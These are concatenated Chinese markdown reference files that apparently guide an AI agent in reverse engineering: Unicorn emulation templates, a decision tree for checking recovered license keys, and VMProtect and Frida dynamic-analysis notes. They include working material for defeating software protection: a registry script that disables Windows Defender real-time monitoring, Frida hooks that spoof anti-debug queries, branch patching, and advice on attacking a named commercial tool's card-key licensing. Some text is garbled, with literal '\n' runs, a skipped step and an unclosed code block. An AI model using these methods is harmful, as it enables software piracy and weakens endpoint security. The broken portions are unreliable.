    log(f"[+] 模拟完成, 返回值: 0x{ret_val:X} ({ret_val})\n")

    return {
        "success": True,
        "data": {
            "func_addr": hex_addr(func_addr),
            "func_size": func_size,
            "return_value": ret_val,
            "return_value_hex": hex(ret_val),
        },
        "error": None,
    }


run_headless(_main)
```

---

## 模板 2: 纯 Python 脚本（不依赖 IDA）

> 在 Python 进程中直接运行，需要手动提供二进制数据。适用于算法验证。
> **必须使用 `python` 运行**（需要 unicorn 包，安装在 venv 中）。

```python
"""Unicorn 模拟执行 — 纯 Python 模板

从文件加载二进制数据，用 Unicorn 模拟执行指定函数。
"""

import struct
import sys

from unicorn import Uc, UC_ARCH_X86, UC_MODE_32, UC_MODE_64
from unicorn.x86_const import (
    UC_X86_REG_EAX, UC_X86_REG_ESP, UC_X86_REG_EIP,
    UC_X86_REG_RAX, UC_X86_REG_RSP, UC_X86_REG_RIP,
)


def emulate_function(binary_path, func_offset, func_size, base_addr=0x400000, is_64=False):
    with open(binary_path, "rb") as f:
        binary_data = f.read()

    mode = UC_MODE_64 if is_64 else UC_MODE_32
    mu = Uc(UC_ARCH_X86, mode)

    map_size = ((len(binary_data) + 0xFFF) // 0x1000) * 0x1000 + 0x10000
    mu.mem_map(base_addr, map_size)
    mu.mem_write(base_addr, binary_data)

    STACK_BASE = 0x7FF00000
    STACK_SIZE = 0x100000
    mu.mem_map(STACK_BASE, STACK_SIZE)

    if is_64:
        mu.reg_write(UC_X86_REG_RSP, STACK_BASE + STACK_SIZE - 0x1000)
    else:
        mu.reg_write(UC_X86_REG_ESP, STACK_BASE + STACK_SIZE - 0x1000)

    # 写入测试数据到数据区
    DATA_BASE = 0x80000000
    mu.mem_map(DATA_BASE, 0x10000)
    test_input = b"test_input_data"
    mu.mem_write(DATA_BASE, test_input)

    func_addr = base_addr + func_offset
    end_addr = func_addr + func_size

    try:
        mu.emu_start(func_addr, end_addr, timeout=10 * 1000000)
    except Exception as e:
        print(f"[!] 模拟失败: {e}")
        return None

    if is_64:
        return mu.reg_read(UC_X86_REG_RAX)
    else:
        return mu.reg_read(UC_X86_REG_EAX)


if __name__ == "__main__":
    if len(sys.argv) < 4:
        print(f"用法: python {sys.argv[0]} <二进制文件> <函数偏移(hex)> <函数大小>")
        sys.exit(1)

    binary_path = sys.argv[1]
    func_offset = int(sys.argv[2], 16)
    func_size = int(sys.argv[3])

    result = emulate_function(binary_path, func_offset, func_size)
    if result is not None:
        print(f"[+] 返回值: {result} (0x{result:X})")
```

---

## 常见陷阱

| 陷阱 | 说明 |
|------|------|
| 地址映射不一致 | IDA 数据库地址 ≠ Unicorn 映射地址。需要对齐或使用固定 BASE |
| 栈空间不足 | 默认 1MB 栈足够大多数函数，但递归函数可能溢出 |
| 未处理系统调用 | 模拟不包含 OS API 调用（如 malloc、printf）。遇到时需手动 hook 返回值 |
| 浮点指令 | Unicorn 默认不映射浮点寄存器。需要时手动映射 |
| 自修改代码 | 某些壳/保护会修改自身代码。需要在写操作后重新读取 |
| 函数边界判断 | `emu_start` 的结束地址不一定是下一条指令。用 `emu_stop()` 在 hook 中手动停止更可靠 |

<!-- from verification-patterns.md -->
# 结果验证完整方案

> AI 编排器在需要验证分析结果时按需加载。

## 触发条件

分析结果（license/key/password）需要验证时。

---

## 完整验证决策树

```
第一步：能否定位到验证函数？
├─ 能 → 函数是否"干净"（纯计算，不调系统 API，无 SEH）？
│       ├─ 是 → Unicorn 模拟原函数（方案 E1）
│       └─ 否 → Q: 程序类型？
│               ├─ DLL → ctypes 加载调用（方案 E2）
│               ├─ CLI EXE → Hook 注入参数 + Hook 读返回值（方案 C1）
│               │           （Hook 可精确控制参数和读取返回值，subprocess 仅能传命令行参数，无法精确验证）
│               └─ GUI EXE → Hook 注入参数 + Hook 读返回值（方案 C1）
└─ 不能 → Q: 程序类型？
        ├─ 命令行程序 → subprocess 运行，传参，读 stdout/退出码（方案 E3）
        ├─ DLL → 枚举导出函数 + ctypes 逐个调用（方案 E4）
        └─ GUI 程序 → 视觉驱动 GUI 自动化（首选）
                      ├─ 截图 → MCP 定位控件 → 键鼠操作 → 截图读结果
                      │   ├─ 控件 ID 未知 → --discover
                      │   ├─ 标准操作 → 默认模式
                      │   ├─ 输入不进去 → --hook-inject
                      │   ├─ 读不出结果 → --hook-result
                      │   └─ 全部失败 → Patch 排除法 → 用户人工确认
                      └─ 全部失败 → Patch 排除法 → 用户人工确认
```

判断验证成功/失败的分层方案:
- **候选观察**: Hook 记录指定输入/ABI/调用点的返回值和比较路径；需核查调用确实命中且观测器有效，正负对照和原程序复跑后才能给有界行为结论，不保证普遍可靠
- **第二层（后备）**: 观察程序多维行为（新窗口/文本变化/退出码），原样报告由 AI 判断

---

## 方案 E1: Unicorn 模拟原函数

**适用**: 已定位验证函数 + 函数"干净"（纯计算，不调系统 API，无 SEH）

### 实现要点

1. 从 IDA 数据库提取函数代码和所需段数据，加载到 Unicorn
2. 设置栈空间（默认 1MB）
3. 写入测试数据到数据区
4. 按调用约定设置参数（cdecl: 栈上；thiscall: ECX + 栈上；x64: RCX/RDX/R8/R9 + 栈上）
5. 执行并读取返回值（EAX/RAX）

### 常见陷阱

| 陷阱 | 说明 |
|------|------|
| 地址映射不一致 | IDA 数据库地址 ≠ Unicorn 映射地址，需要对齐 |
| 未处理系统调用 | 模拟不包含 OS API（malloc/printf 等），遇到时需手动 hook 返回值 |
| 浮点指令 | Unicorn 默认不映射浮点寄存器，需要时手动映射 |
| SEH | 遇到 SEH 时 Unicorn 无法处理，应切换到 Hook 方案（方案 C1） |
| 函数边界判断 | `emu_start` 的结束地址不一定是下一条指令，用 `emu_stop()` 在 hook 中手动停止更可靠 |

### 模板

详见 `unicorn-templates.md`。

---

## 方案 E2: ctypes 加载调用（DLL）

**适用**: 已定位验证函数 + 函数不干净 + 程序类型为 DLL

DLL 天然支持进程内加载，ctypes 比 Hook 更简单可靠（无需 spawn/attach/message 循环）。

### 实现要点

```python
import ctypes

dll = ctypes.CDLL(path)       # __cdecl
# 或 dll = ctypes.windll(path)  # __stdcall

func = dll.validate
func.argtypes = [ctypes.c_char_p, ctypes.c_char_p]
func.restype = ctypes.c_int

result = func(b"username", b"license_key")
```

### 注意事项

- DLL 可能有依赖缺失（`LoadLibrary` 失败），需捕获 `OSError`
- 32-bit DLL 无法在 64-bit Python 中加载，需匹配架构
- 设置 `argtypes` 和 `restype` 确保调用约定正确

### 回退链

ctypes 加载调用 → Hook inject/result（Frida 模板，见方案 C1）→ 用户确认

---

## 方案 E3: 命令行程序验证

**适用**: 未定位验证函数 + 程序类型为命令行

### 实现要点

```python
import subprocess

# 传参方式 1：命令行参数
result = subprocess.run(
    [exe_path, "username", "license_key"],
    capture_output=True, text=True, timeout=30
)

# 传参方式 2：stdin
result = subprocess.run(
    [exe_path],
    input="username\nlicense_key\n",
    capture_output=True, text=True, timeout=30
)

# 判断
if result.returncode == 0 and "success" in result.stdout.lower():
    print("验证通过")
```

### 成功判断

- 退出码 0 + stdout 包含成功关键词 → 通过
- 退出码非 0 或 stdout 包含错误关键词 → 失败
- stdout 无明确关键词 → 需要进一步分析

### 回退链

subprocess 读 stdout → Hook inject/result（Frida 模板，见方案 C1）→ Patch 排除法 → 用户确认

---

## 方案 E4: DLL 导出函数调用

**适用**: 未定位验证函数 + 程序类型为 DLL

### 实现要点

1. **枚举导出函数**: 用 Python `pefile` 库或 IDA 脚本枚举
2. **识别验证函数**: 函数名含 validate/verify/check/serial/license
3. **逐个调用**: 用 ctypes 传入测试参数，观察返回值

```python
import pefile

pe = pefile.PE(dll_path)
for export in pe.DIRECTORY_ENTRY_EXPORT.symbols:
    if export.name:
        print(f"  {hex(export.address)}: {export.name.decode()}")
```

### 回退链

ctypes 直接调用 → Hook inject/result（Frida 模板，见方案 C1）→ 用户确认

---

## GUI 视觉驱动方案（首选）

**适用**: 未定位验证函数 + 程序类型为 GUI

### 核心思路

用多模态 LLM（zai-mcp-server）识别截图中的控件位置和文字，用坐标级键鼠操作（pyautogui + pyperclip）模拟人的操作，用截图对比判断操作结果。不依赖控件 API，跨框架通用。

### 操作流程

1. 截图 → MCP 识别控件坐标和文字
3. 再截图 → MCP 对比判断结果

详细操作流程见 `gui-automation.md`。


触发条件: MCP 连续 2 次超时 或 MCP 服务完全不可用。
一旦降级，每次操作前仍尝试 MCP（1 次），恢复则切回视觉驱动。

---

## 方案 C1: Hook 注入 + Hook 读取（通用核心方案）

**适用**: 已定位验证函数 + 函数不干净（调系统 API、有 SEH）+ 程序类型为 EXE（CLI 或 GUI）

### 核心思路

"程序自己跑自己的代码"比"我们模拟它的代码"更可靠。Hook 方案让程序正常运行，只在关键点拦截。

### Hook 注入参数


**CLI EXE / DLL**: 参照 `frida-hook-templates.md` 模板 1 手动编写 Frida 脚本，标准流程:
```
spawn(target) → attach(pid) → script = create_script(hook_code) → load → resume(pid)
→ 触发验证（CLI 自动执行，GUI 需要手动或自动化触发）
→ 读取 Hook 输出的参数/返回值 → cleanup
```

Agent 操作步骤: 读取 `frida-hook-templates.md` → 复制模板 1 → 替换地址和参数 → 保存为临时脚本 → 用 `python` 执行

### Hook 读取结果


**CLI EXE / DLL**: 参照 `frida-hook-templates.md` 模板 3（比较函数 Hook）手动编写

### 比较函数 Hook 示例

> 详细的 Hook 模板见 `frida-hook-templates.md` 模板 3（含 memcmp/strcmp 通用 Hook）。
> 以下为验证场景的快速参考：

Hook memcmp 捕获内存比较，在 `onLeave` 中读取两个缓冲区内容和比较结果。
Hook strcmp 捕获字符串比较，在 `onEnter` 中读取两个字符串。
两者都通过 `send()` 将结果传回 Python 端，用于判断验证是否通过。

---

## 常见失败与切换

> 以下失败模式与 Agent prompt 中的"常见失败模式与切换方向"表互补，本表聚焦验证环节。

| 失败现象 | 切换方向 |
|---------|---------|
| SetDlgItemTextA 不生效 | 切 SendMessage(WM_SETTEXT) 直接发到控件句柄 |
| Frida spawn 后进程立即崩溃 | 切 IDA 调试器 code cave 注入 |
| Frida attach 失败（反调试） | 切 IDA 调试器，或 Patch 反调试检测 |
| 标准 MD5/hash 结果不匹配 | 切"对比验证"：先确认输入，再逐项检查差异 |
| Unicorn 遇到 SEH 崩溃 | 切 Hook 注入方案（让程序自己跑） |
| ctypes 加载 DLL 失败（依赖缺失） | 用 Dependencies 工具检查依赖，或 Hook 方案 |
| 命令行程序无 stdout 输出 | 检查是否读 stderr，或 Hook 验证函数返回值 |

---

## Patch 排除法（二分定位）

**适用**: 验证 pipeline 中某个阶段导致失败，需要定位具体失败点。

### 静态 Patch（IDA 数据库修改）

#### 步骤

1. 从 pipeline 末尾开始 patch，每次只 patch 一个检查点
2. 常见 patch 方式：`jnz` → `jz` 或 `jmp`（改 1-2 字节）
3. 找到"patch 后通过"的点 → 该点之前就是真正的失败阶段
4. 找到失败点后恢复原始字节

#### 实现要点

- 用 IDA 的 `read_data bytes` 读取原始字节，保存备份
- 从 pipeline 末尾开始向前逐个 patch
- 每次只 patch 一个检查点
- **必须恢复原始字节**，不保留 patch

### 运行时 Patch（process_patch.py）

当需要 patch 运行中的进程并捕获结果时，使用 `process_patch.py`（替代手写 ctypes 脚本）：

```bash
"python" "scripts/process_patch.py" \
  --exe TARGET.EXE \
  --patch 0x401234:EB \
  --capture 0x422480:16 \
  --trigger click:1002 \
  --output "task-dir/patch_result.json"
```

完整参数参考见 `process-patch-reference.md`。

<!-- from vmp-elf-protection.md -->
# ELF VMP (Virtual Machine Protection) 架构与实现

> SHVMP 项目实战经验。项目地址: https://github.com/ADWMC/shvmp

## 核心架构

```
输入 ELF → 解析符号表 → 获取函数地址/大小
    ↓
UnicornAnalyzer.analyzeFunction() → 模拟执行 ARM64 指令
    ↓
生成 VM 字节码 (.bin) → ChaCha20 加密
    ↓
vmcore.c (Unicorn 引擎) 读取 .bin → 运行时执行 VM 字节码
    ↓
输出保护后的 ELF
```

## 关键设计决策

### 1. Unicorn 引擎 vs 手写 VM

**选择 Unicorn 的理由:**
- 不需要自己实现 60+ ARM64 操作码
- 直接使用 `UC_ARM64_REG_*` 常量，无寄存器映射问题
- 指令对齐问题由 Unicorn 内部处理

**代价:**
- 依赖 libunicorn-dev（体积 ~2MB）
- 需要交叉编译 aarch64 版本

### 2. 操作码设计（25 个）

```
STOP=0, MEMR=1, MEMW=2, XOR=3, ADD=4, SUB=5, SHR=6, SHL=7,
CMP=8, JMP=9, RDTSC=10, MUL=11, DIV=12, AND=13, OR=14,
SAR=15, ROR=16, ROL=17, LOADH=18, LOADB=19, STOREH=20,
STOREB=21, CSEL=22, NATIVE=23, VMEXIT=24
```

覆盖 95% 的 ARM64 常见指令。不支持的指令用 NATIVE 回退到原生执行。

### 3. 字节码格式（VMPacker 风格）

```
[uint32 arg_count]       # 1=R, 2=RR, 3=RRR, 4=RRI
[uint64 insn_addr]       # 原始指令地址
[uint64 reg_id]          # 目标寄存器 ID (Unicorn 常量)
[uint64 value_type]      # 0=寄存器, 1=立即数
[uint64 prev_value]      # 执行前值
[uint64 curr_value]      # 执行后值
[uint32 padding]         # 对齐
[char[8] mnemonic]       # 指令助记符
[char[64] operand_str]   # 操作数字符串
```

### 4. 加密层设计

| 层 | 算法 | 用途 |
|----|------|------|
| 密钥派生 | SHA256(ELF前64字节) + ChaCha20(固定盐) | 每个二进制独立密钥 |
| 段加密 | ChaCha20（每段独立 nonce = base_nonce XOR 段索引） | .text 段加密 |
| 按页加密 | ChaCha20（每页独立 nonce = base_nonce + page_index） | 4KB 分页 |
| 字节码加密 | XOR + 字节反转 | VM 字节码保护 |
| 操作码加密 | XOR(操作码, key, 位置) | 防静态分析 |

### 5. 反调试设计

Loader 层（C 实现）:
- ptrace 自检（PTRACE_TRACEME）
- /proc/self/status TracerPid 检测
- 时间差检测（CLOCK_MONOTONIC, 10ms 阈值）
- /proc/self/fd 扫描 Frida 管道

VM 层:
- RDTSC 操作码（运行时时间戳检测）

## 项目文件结构

```
shvmp/
├── src/
│   ├── python/
│   │   ├── unicorn_analyzer.py    # Unicorn 函数分析器
│   │   ├── vm_bytecode.py         # VM 字节码定义 (25 操作码)
│   │   ├── vm_compiler.py         # 字节码编译器 (支持 use_unicorn)
│   │   ├── vm_crypto.py           # 指令集 + 加密器
│   │   ├── vmp_protector.py       # VMP 保护器 (整合 Unicorn)
│   │   ├── binary_patch.py        # ELF 注入 + 按页加密
│   │   ├── arm64_disasm.py        # ARM64 反汇编器
│   │   └── elf_parser.py          # ELF 解析器
│   ├── c/
│   │   ├── vm/
│   │   │   ├── vm_exec.c          # VM 字节码解释执行器
│   │   │   ├── vm_core.h          # VM 核心头文件
│   │   │   └── vmcore.c           # Unicorn 驱动 VM 执行引擎
│   │   ├── loader/
│   │   │   └── loader.c           # 自解压 loader (ChaCha20/AES)
│   │   └── cli/
│   │       └── main.c             # CLI 入口
│   └── qt_ui/                     # Qt GUI (可选)
├── tests/
├── docs/
│   └── tasks-cloud-execution.md   # 任务清单 (4 阶段)
└── Makefile
```

## 任务推进策略\n\nSHVMP 采用 4 阶段推进（见 tasks-cloud-execution.md）:\n\n| 阶段 | 优先级 | 状态 | 内容 |\n|------|--------|------|------|\n| P0 | 立即 | ✅ 完成 | Makefile 交叉编译、Loader 修复、反调试、Key 派生 |\n| P1 | 本周 | ✅ 完成 | Unicorn 分析器、字节码编译器、vmcore.c、操作码扩展、按页加密 |\n| P2 | 下周 | 待开始 | Loader 自身加密、多轮加密、CI/CD、字符串分类加密 |\n| P3 | 后续 | 待开始 | VM 字节码加密、多 VM 实例、延迟解密、伪造符号表 |\n\n## P1 实现细节（已完成）\n\n### vmcore.c API\n\n```c\nuint64_t vm_jumpto(\n    const char *bin_path,      // .bin 文件路径 (VMPacker 格式 120 字节/条)\n    uint64_t *reg_init,        // 寄存器初始值 (可选, NULL=默认)\n    uint64_t support_cmd,      // 支持的操作码位图\n    uint64_t support_reg       // 支持的寄存器位图\n);\n// 返回 X0 寄存器最终值\n// 编译: gcc -o vmcore vmcore.c -lunicorn\n// 独立版: gcc -DVMCORE_STANDALONE -o vmcore-cli vmcore.c -lunicorn\n```\n\n### PageEncryptor 实现\n\nPython 端独立 ChaCha20 实现（与 loader.c 对齐），避免运行时依赖：\n- `encrypt_text_segment(text_data, base_nonce, key)` → (encrypted, page_boundaries)\n- `decrypt_text_segment(encrypted_data, base_nonce, key, original_size)` → decrypted\n- 每页 nonce: `base_nonce[20:24] XOR page_index_LE32`\n\n### 向后兼容模式\n\nvm_bytecode.py 扩展到 25 操作码后，为 unicorn_analyzer.py 保留别名：\n```python\nNOP = 25    # 空操作\nLOAD = 26   # 加载立即数 (兼容)\nSTORE = 27  # 存储 (兼容)\nMOV = 28    # 寄存器移动 (兼容)\n```\nunicorn_analyzer 的翻译逻辑使用这些别名，vmcore.c 通过 mnemonic 字符串识别。\n\n### 并行任务模式\n\nSHVMP 是多文件 C+Python 项目，适合 delegate_task 并行：\n- Subagent 1: Python 分析器/字节码 (unicorn_analyzer.py + vm_bytecode.py)\n- Subagent 2: C VM 引擎 (vmcore.c + Makefile)\n- Subagent 3: 加密/编译器 (binary_patch.py + vm_compiler.py)\n- 主线程: vm_crypto.py + vm_core.h + vm_exec.c + vmp_protector.py\n\n关键: 每个 subagent 的 context 必须包含完整的文件路径和期望格式，不依赖对话历史。

## 常见陷阱

| 问题 | 原因 | 解决 |
|------|------|------|
| Unicorn 分析结果与原生执行不一致 | 未初始化内存/栈导致 Unicorn 行为差异 | 设置完整初始寄存器状态 + 映射栈内存 |
| 交叉编译 loader 链接失败 | Android NDK 缺少 libunicorn | 需要静态编译 Unicorn 或用 NDK 交叉编译 |
| 按页加密后 ELF 段对齐错乱 | 4KB 页边界与 ELF 段边界不一致 | 加密前记录页边界信息到 packed header |
| vmp_protector 用 Unicorn 模式时崩溃 | 未处理未知指令（NATIVE 回退不完整） | 保证所有 ARM64 指令都有对应的 VMOperation 或 NATIVE 回退 |
| Windows 上 patch 工具对 /tmp/ 路径失败 | patch 工具将 /tmp/ 解析为 C:\\tmp\\ | 用 execute_code + read_file/write_file 操作，避免 patch 工具的路径解析 |
| patch 替换 class 定义时误删相邻类 | patch 匹配 `class X:` 可能吞掉后续 class | 插入新 class 用 write_file 精确定位，不用 patch 匹配 class 头 |

## SHVMP v3.0 变体（ADLI 样本，2026-07）

> 完整分析报告见 `elvmp-analysis-workflow.md`

v3.0 与上述参考架构的关键差异：

| 特性 | 参考架构 | v3.0 (ADLI) |
|------|---------|-------------|
| VM 层 | 25 操作码 Unicorn VM | **无 VM 层**，直接解密执行 |
| 加密 | ChaCha20 按页 | AES-CTR + ChaCha20 **双算法** |
| 密钥 | 单阶段 | **两阶段**（本地派生 + 服务端 HTTP） |
| 传输 | - | HTTP 明文 (最大弱点) |
| Loader 符号 | 已 strip | **未 strip** (函数名完整暴露) |
| Payload | 按页加密 | 13MB 全量附加加密 |

服务端通信格式：
```
POST http://<server>:8080/api
User-Agent: shvmp-loader/3.0
Body: {"elf_fingerprint":"%s"}
Resp: {"key2":"...", "nonce":"..."}
```

攻击面优先级：HTTP 中间人 > Hook decrypt_data > Hook execve > 静态 derive_key 逆向

## 安全加固检查清单

> 详见 `commercial-hardening-standards.md`

### 失败态统一（P0）

loader.c 中所有失败路径应统一为：
```c
// 不同失败原因 → 相同外部行为
secure_zero(derived_key, sizeof(derived_key));
_exit(0);  // 不是 return 1，不打印任何消息
```

### 保护链闭合（P0）

```
□ strings 看不到关键字符串
□ .text 段加密完整
□ .rodata 段加密（常见遗漏）
□ loader 不是明文
□ VM metadata 不暴露操作码表
□ key 不是硬编码
```

### 二次打包防御（P0）

```
□ 修改 .text 后 hash 校验拒绝执行
□ 替换 loader 后无法解密
□ 修改 VM bytecode 后校验失败
```

<!-- from vmp-pe-fast-triage.md -->
# VMProtect PE 快速识别与决策

> 本文是 PE 个案观察点，不能由节名或字符串缺失确认 VMProtect、完整加密或 API hook 失效。先读 `protection-detection-methodology.md`；目标不可见时按 `packer-handling.md` 设计实验。

## 快速识别（3步内形成候选）

### Step 1: PE 节名检测
```bash
python -c "
import struct
with open('target.exe', 'rb') as f:
    data = f.read()
pe = struct.unpack_from('<I', data, 0x3C)[0]
n = struct.unpack_from('<H', data, pe+6)[0]
magic = struct.unpack_from('<H', data, pe+0x18)[0]
off = pe + 0x18 + (0xF0 if magic==0x20b else 0xE0)
for i in range(n):
    name = data[off+i*40:off+i*40+8].rstrip(b'\x00').decode('ascii','ignore')
    print(f'  {name}')
"
```

**VMP 特征节名**：
- `.winlice` / `.boot` / `.vmp0` / `.vmp1` — 曾见于特定构建；均可改名或伪造，需进一步验证入口、映射与数据流

### Step 2: 确认加密
```bash
# 搜索目标相关的静态线索；命中或未命中均不单独证明加密状态
python -c "
import re
with open('target.exe', 'rb') as f:
    data = f.read()
urls = re.findall(rb'https?://[\x20-\x7e]{8,}', data)
print(f'URLs found: {len(urls)}')
domains = re.findall(rb'[a-zA-Z0-9\-]{2,30}\.(?:com|cn|net|org|io)', data)
print(f'Domains found: {len(domains)}')
"
```

如果 URLs=0 且 Domains=0，仅说明当前搜索未命中；继续核查目标函数、资源、编码形式及静态可见性。仅当目标不可见且有相关运行时变换证据时才评估受控动态。

### Step 3: 入口点确认
```python
import struct
pe = struct.unpack_from('<I', data, 0x3C)[0]
entry_rva = struct.unpack_from('<I', data, pe+0x28)[0]
img_base = struct.unpack_from('<Q', data, pe+0x30)[0]
# entry RVA 落在候选节内只是装载入口线索，不能证明是 VM dispatcher
```

## 决策树

```
目标静态不可见且受控动态条件成立后（以下是个案候选观察手段，需校准）：
├─ 有 GUI 服务器（能运行 .exe）
│  ├─ 方案 A: Frida spawn + Nt* 导出 hook（先确认目标确实经过这些导出）
│  │  → 用 enumerateExports() 找 NtDeviceIoControlFile / NtCreateFile 等
│  │  → 捕获 DNS 查询（ioctl 0x12000f）、TCP 连接（ioctl 0x120007）
│  │  → 某些路径可绕开 Win32 API hook；需用正对照校准覆盖
│  ├─ 方案 B: Frida 内存扫描（离线验证场景）
│  │  → setTimeout 等 10-12 秒让 VMP 解包
│  │  → 扫描 UTF-16LE 中文字符串找验证消息
│  │  → pywinauto UIA 交互触发验证（Qt6 不响应 SendInput/WmChar）
│  ├─ 方案 C: Fiddler/Charles 抓包（如果有网络验证）
│  │  → 无需调试器，直接看 HTTP(S) 请求
│  │  → ⚠️ VMP 可能用直接系统调用绕过 WinHTTP/WinINET
│  └─ 方案 D: x64dbg + ScyllaHide（VMP3.x 基本不可行）
│     → ScyllaHide 插件和 CLI 注入器均被 VMP 检测
│     → 仅在 VMP 反调试较弱时可能有效
│
└─ 无 GUI 服务器（headless）
   ├─ 让用户在本地运行 + 抓包，把请求内容发回来
   ├─ 搜索社区已有 dump/patch（搜索引擎/GitHub/论坛）
   └─ 分析服务端端点（如果用户提供了域名/IP）
```

**⚠️ 前置条件：必须先处理 Windows Defender，否则进程 7 秒后退出码 33。** 见 `vmp-pe-frida-windows.md` 前置条件章节。

## 常见 VMP 保护的软件类型

- 游戏外挂/辅助工具
- 付费软件的 license 保护
- 自动化工具（如本例 "Relink自动脑机"）

这类软件通常有网络验证（卡密系统），突破口在服务端而非客户端。

<!-- from vmp-pe-frida-windows.md -->
# VMProtect PE + Frida 动态分析（Windows 桌面）

> 适用场景：VMP 加壳的 Windows PE 程序（`.winlice` + `.boot` 节），需要在 Windows 桌面机上动态分析。
> 与 `vmp-elf-protection.md`（ELF VMP 架构文档）互补，本文聚焦 **Windows + Frida 实战**。
> 本文档基于 Relink自动脑机7.2.2 (Qt6 + VMP3.x + 离线卡密验证) 实战验证。

## ⚠️ 前置条件：Windows Defender

**Windows Defender 会在 7 秒内拦截并隔离未知来源的 .exe。** 必须在分析前加排除：

```powershell
# 方法1: GUI（推荐）
# Windows 安全中心 → 病毒和威胁防护 → 管理设置 → 排除项 → 添加文件

# 方法2: 注册表（需要管理员权限）
python -c "
import winreg
key = winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, r'SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection', 0, winreg.KEY_SET_VALUE)
winreg.SetValueEx(key, 'DisableRealtimeMonitoring', 0, winreg.REG_DWORD, 1)
winreg.CloseKey(key)
"

# 方法3: PowerShell（如果 Add-MpExclusion 可用）
Add-MpExclusion -Path 'C:\path\to\target.exe'
Add-MpExclusion -Path 'C:\x64dbg'
```

**不加排除就跑 = 进程 7 秒后退出码 33，或 Error 225 "文件包含病毒"。**

## 快速决策

```
拿到 VMP PE 后:
  1. 确认壳类型
     python -c "
     import struct
     with open('target.exe','rb') as f: data=f.read()
     pe=struct.unpack_from('<I',data,0x3C)[0]
     n=struct.unpack_from('<H',data,pe+6)[0]
     magic=struct.unpack_from('<H',data,pe+0x18)[0]
     off=pe+0x18+(0xF0 if magic==0x20b else 0xE0)
     for i in range(n):
         s=data[off+i*40:off+i*40+8].rstrip(b'\x00').decode('ascii','ignore')
         if s in ('.winlice','.boot','.vmp0','.vmp1'):
             print(f'VMP: {s}')
     "
     → 有 `.winlice` + `.boot` = VMP3.x

  2. 判断验证类型
     启动程序 → 有 GUI 登录框？
     → 有：用 pywinauto UIA 交互（见下方）
     → 无：看 netstat 是否有外部连接

  3. 网络 vs 离线
     先 ipconfig /flushdns
     触发一次验证
     netstat -ano | findstr <PID>
     ipconfig /displaydns
     → 有外部连接 → 重点抓包分析
     → 无外部连接 → 离线验证，需要逆向算法或 patch

  4. 如果验证是离线的
     → Frida 内存扫描找验证字符串（见下方）
     → x64dbg 内存断点追溯验证函数
     → 或搜索社区已有 dump
```

## VMP 对 Frida 的影响

### 直接系统调用确认

**Frida API hook 对 VMP 完全无效（已验证）。** 以下 hook 全部 0 行日志：
- kernel32.dll: CreateFileW, VirtualProtect, LoadLibrary
- wininet.dll: InternetConnect, HttpSendRequest
- ws2_32.dll: connect, send, recv
- dnsapi.dll: DnsQuery_A, DnsQuery_W, DnsQueryEx

**但 Nt* 导出 hook 有效（已验证）。** 通过 `enumerateExports()` + `Interceptor.attach` 可以 hook：
- NtDeviceIoControlFile — 捕获 DNS 查询（ioctl 0x12000f）和 TCP 连接
- NtProtectVirtualMemory — 监控 VMP 解包时的内存权限变更
- NtAllocateVirtualMemory — 监控内存分配
- NtQueryInformationProcess — 反调试绕过
- NtCreateFile — 文件操作（需要解析 OBJECT_ATTRIBUTES 结构）
- NtCreateSection / NtMapViewOfSection — DLL 加载

**关键发现：** VMP 的直接系统调用仍然经过 ntdll 的导出函数 stub（`mov r10,rcx; mov eax,syscallnum; test byte [...],1; syscall`），所以 ntdll 导出级 hook 能捕获到。只有绕过 ntdll 导出的纯 `syscall` 指令级调用才无法 hook。

### Nt* 导出 hook 实战模板

```javascript
// 找所有 Nt* 导出（不依赖 Module.findExportByName）
var ntExports = {};
Process.findModuleByName('ntdll.dll').enumerateExports().forEach(function(e) {
    if (e.name && e.name.startsWith('Nt') && e.type === 'function') {
        ntExports[e.name] = e.address;
    }
});

// Hook NtDeviceIoControlFile 捕获网络活动
var ndioc = ntExports['NtDeviceIoControlFile'];
if (ndioc) {
    Interceptor.attach(ndioc, {
        onEnter(args) {
            this.handle = args[0];
            this.ioctl = args[5].toInt32();
            this.inBuf = args[6];
            this.inLen = args[7].toInt32();
        },
        onLeave(retval) {
            if (this.ioctl === 0x12000f) {
                // DNS 查询 — 但缓冲区格式不是标准 DNS，是 Windows DNS Client 内部结构
                send('[DNS-QUERY] handle=0x' + this.handle.toString(16));
            }
            if (this.ioctl === 0x120007) {
                // TDI_CONNECT — TCP 连接
                try {
                    var buf = this.inBuf.readByteArray(Math.min(32, this.inLen));
                    var arr = new Uint8Array(buf);
                    if (arr.length >= 8) {
                        var port = (arr[2] << 8) | arr[3];
                        var ip = arr[4] + '.' + arr[5] + '.' + arr[6] + '.' + arr[7];
                        send('[TCP-CONNECT] ' + ip + ':' + port);
                    }
                } catch(e) {}
            }
        }
    });
}
```

### 判断网络 vs 离线（已验证方法）

```bash

| 方式 | 结果 |
|------|------|
| `frida.spawn()` | ✅ 进程在 VMP 初始化前暂停，hook 可以加载 |
| `frida.attach()` 已运行进程 | ❌ VMP 反调试检测 → 进程直接退出 (returncode=-1) |

**结论：** 必须用 `frida.spawn()`，不能 attach 已运行的进程。

### 反调试绕过（Frida 17.x 兼容写法）

**⚠️ Frida 17.x 关键 API 变更：`Module.findExportByName()` 和 `Memory.readByteArray()` 在 Windows 上会抛 `TypeError: not a function`。** 必须用 `module.enumerateExports()` 遍历替代。

```javascript
// ❌ Frida 17.x 上报 TypeError: not a function
var addr = Module.findExportByName('ntdll.dll', 'NtQueryInformationProcess');

// ✅ 正确写法：用 enumerateExports
var ntQIP = null;
Process.findModuleByName('ntdll.dll').enumerateExports().forEach(function(e) {
    if (e.name === 'NtQueryInformationProcess') ntQIP = e.address;
});

// ❌ Frida 17.x 上报 TypeError: not a function
var buf = Memory.readByteArray(address, size);
var arr = new Uint8Array(buf); // 失败

// ✅ 正确写法：用 readU8 逐字节读取
var byte = address.add(offset).readU8();
```

反调试 hook（用 enumerateExports 写法）：

```javascript
var ntQIP = null;
Process.findModuleByName('ntdll.dll').enumerateExports().forEach(function(e) {
    if (e.name === 'NtQueryInformationProcess') ntQIP = e.address;
});
if (ntQIP) {
    Interceptor.attach(ntQIP, {
        onEnter(args) {
            this.cls = args[1].toInt32();
            this.info = args[2];
        },
        onLeave(retval) {
            if (this.cls === 7) { this.info.writeU32(0); }           // ProcessDebugPort
            if (this.cls === 0x1E) { retval.replace(0xC0000353); }   // ProcessDebugObjectHandle
            if (this.cls === 0x1F) { this.info.writeU32(1); }        // ProcessDebugFlags
        }
    });
}
```

